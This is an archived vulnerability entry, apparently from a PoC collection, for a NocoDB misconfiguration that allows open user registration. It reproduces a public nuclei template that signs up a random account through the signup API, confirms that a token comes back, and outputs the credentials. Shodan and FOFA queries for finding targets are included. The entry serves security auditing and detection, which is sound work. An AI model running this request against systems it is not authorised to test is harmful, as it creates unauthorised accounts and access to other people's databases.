---
title: 'nocodb-public-registration-enabled: NocoDB Public Registration Enabled'
cve: ''
severity: 中危
type: ''
vendor: nocodb
product: NocoDB
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nocodb-public-registration-enabled.yaml
biupoc_url: https://poc.biu.life/ti/tM7z-hpW-QY_aINt1nrnYxBOBQ-GtkDRK5JqjuhUJnAEQr6UCzc4zyc8tDAML5NRsoabewn1k4btXX0M-CM41RF0Qd1jWWXx0lRntok
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nocodb-public-registration-enabled.yaml
- https://cve.imfht.com/poc_detail/9a0512071bc080c07ddf83f7ad9b75d84b5f97f1?lang=en
- https://github.com/nocodb/nocodb/issues/284
- https://nocodb.com/docs/product-docs/account-settings/oss-specific-details
- https://nocodb.com/docs/self-hosting/environment-variables
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://community.nocodb.com/t/disable-signup-jan-18/148
---

# nocodb-public-registration-enabled: NocoDB Public Registration Enabled

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tM7z-hpW-QY_aINt1nrnYxBOBQ-GtkDRK5JqjuhUJnAEQr6UCzc4zyc8tDAML5NRsoabewn1k4btXX0M-CM41RF0Qd1jWWXx0lRntok) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：NocoDB
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Detected NocoDB instances that allow public user registration without requiring an invitation. This misconfiguration allows anyone to create an account on the NocoDB instance, potentially leading to unauthorized access to databases and sensitive information.

## PoC

```yaml
id: nocodb-public-registration-enabled

info:
  name: NocoDB Public Registration Enabled
  author: pussycat0x
  severity: medium
  description: |
    Detected NocoDB instances that allow public user registration without requiring an invitation. This misconfiguration allows anyone to create an account on the NocoDB instance, potentially leading to unauthorized access to databases and sensitive information.
  reference:
    - https://docs.nocodb.com/getting-started/self-hosted/environment-variables/
    - https://nocodb.com/docs/product-docs/account-settings/oss-specific-details
  metadata:
    max-request: 1
    verified: true
    shodan-query: http.title:"NocoDB"
    fofa-query: title="NocoDB"
    product: nocodb
    vendor: nocodb
  tags: nocodb,misconfig,exposure,intrusive,vuln

variables:
  email: "{{randstr}}@{{rand_base(5)}}.com"
  password: "{{rand_base(8)}}"

http:
  - raw:
      - |
        POST /api/v1/auth/user/signup HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"email":"{{email}}","password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - contains(body, "token\":\"ey")
          - contains(header, 'application/json')
          - "status_code == 200"
        condition: and

    extractors:
      - type: dsl
        dsl:
          - '"Email: " + email + ". Password: "+ password'
# digest: 4b0a00483046022100a7de49c94b5771484ad8894bc2b2ffe1ea701880e8f3f7d3a60d2a719d60fc83022100faa2b68471830c1264a96b4bad3b437a355788c1d120bc824bfd57491c0131c5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_nocodb-public-registration-enabled-nocodb-public-registration-enabled.yaml`](../../pocs/2026/2026_nocodb-public-registration-enabled-nocodb-public-registration-enabled.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nocodb-public-registration-enabled.yaml
- https://cve.imfht.com/poc_detail/9a0512071bc080c07ddf83f7ad9b75d84b5f97f1?lang=en
- https://github.com/nocodb/nocodb/issues/284
- https://nocodb.com/docs/product-docs/account-settings/oss-specific-details
- https://nocodb.com/docs/self-hosting/environment-variables
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://community.nocodb.com/t/disable-signup-jan-18/148
